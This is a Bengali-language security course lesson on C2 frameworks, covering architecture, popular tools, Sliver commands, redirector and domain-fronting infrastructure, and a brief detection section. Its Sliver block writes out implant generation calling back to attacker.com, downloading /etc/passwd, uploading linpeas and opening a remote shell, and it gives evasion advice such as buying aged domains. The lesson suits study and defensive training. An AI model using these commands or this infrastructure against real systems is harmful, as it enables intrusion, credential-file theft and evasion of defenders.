# ক্লাস ৩৫: C2 (Command & Control) Frameworks ☠️

## 📌 এই ক্লাসে যা শিখবেন

- C2 কী ও কিভাবে কাজ করে
- জনপ্রিয় C2 Frameworks
- Cobalt Strike বেসিকস
- Sliver (ওপেন সোর্স C2)

---

## ১. C2 কী?

```
C2 = আক্রমণকারীর central server যেখান থেকে
compromised মেশিনগুলো (agents/beacons) কন্ট্রোল করা হয়।

Architecture:
Attacker → C2 Server → Redirectors → Compromised Hosts (Beacons)

Communication Channels:
├── HTTP/HTTPS → সবচেয়ে সাধারণ, ফায়ারওয়াল বাইপাস
├── DNS → ধীর কিন্তু stealth
├── SMB → Internal pivoting
├── TCP/UDP → সরাসরি কানেকশন
└── WebSocket → Real-time
```

---

## ২. জনপ্রিয় C2 Frameworks

| Framework         | ধরন         | ভাষা   | বিশেষত্ব                  |
| ----------------- | ----------- | ------ | ------------------------- |
| **Cobalt Strike** | Commercial  | Java   | Industry standard ⭐      |
| **Sliver**        | Open Source | Go     | আধুনিক, ফ্রি ⭐           |
| **Havoc**         | Open Source | C/C++  | Cobalt Strike alternative |
| **Mythic**        | Open Source | Python | Modular                   |
| **Covenant**      | Open Source | C#     | .NET focused              |
| **Brute Ratel**   | Commercial  | C      | AV/EDR evasion            |
| **Merlin**        | Open Source | Go     | HTTP/2 C2                 |

---

## ৩. Sliver C2 (ওপেন সোর্স)

```bash
# ইনস্টল
curl https://sliver.sh/install | sudo bash

# চালু
sliver-server

# Implant Generate
generate --http attacker.com -s /tmp/implant.exe     # Windows
generate --http attacker.com -s /tmp/implant -G       # Linux

# Listener
http -l 443

# Session পেলে:
sessions                  # Active sessions
use <SESSION_ID>          # Session ব্যবহার

# Commands:
info                      # System info
ls / pwd / cd             # File system
download /etc/passwd      # ফাইল ডাউনলোড
upload linpeas.sh /tmp/   # ফাইল আপলোড
shell                     # Interactive shell
portfwd add -r 3389       # Port forward
pivots                    # Pivot setup
```

---

## ৪. C2 Infrastructure Design

```
Redirectors → C2 Server রক্ষা করতে

Internet Traffic → CDN/Domain Front → Redirector → C2 Server

Redirector Types:
├── Apache/Nginx reverse proxy
├── Cloud Functions (AWS Lambda, Azure Functions)
├── CDN (Cloudflare, CloudFront)
└── Domain Fronting → বৈধ ডোমেইনের আড়ালে C2 ট্রাফিক

Domain Categorization:
├── Aged domains (পুরনো ডোমেইন কিনুন)
├── Expired domains (Expired ডোমেইন acquire)
└── Categorized domains (ভালো reputation)
```

---

## ৫. C2 Detection ও Defense

```
Blue Team দৃষ্টিকোণ:
├── Beaconing Detection → নিয়মিত interval এ বাইরের সার্ভারে যোগাযোগ
├── JA3/JA3S → TLS fingerprinting
├── DNS Analysis → অস্বাভাবিক DNS queries
├── Network Anomalies → unusual traffic patterns
├── EDR → endpoint level detection
└── SIEM → centralized log analysis
```

---

## ✅ চেকলিস্ট

- [ ] C2 কী ও architecture বুঝি
- [ ] Sliver C2 সেটআপ ও ব্যবহার করতে পারি
- [ ] C2 infrastructure design বুঝি
- [ ] C2 detection methods জানি

---

**🎉 ফেজ ৫ সম্পন্ন! এখন Red Team Operations শিখবেন!**

---

[⬅️ আগের ক্লাস](class-34.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৩৬ — Red Team মেথডলজি](class-36.md)
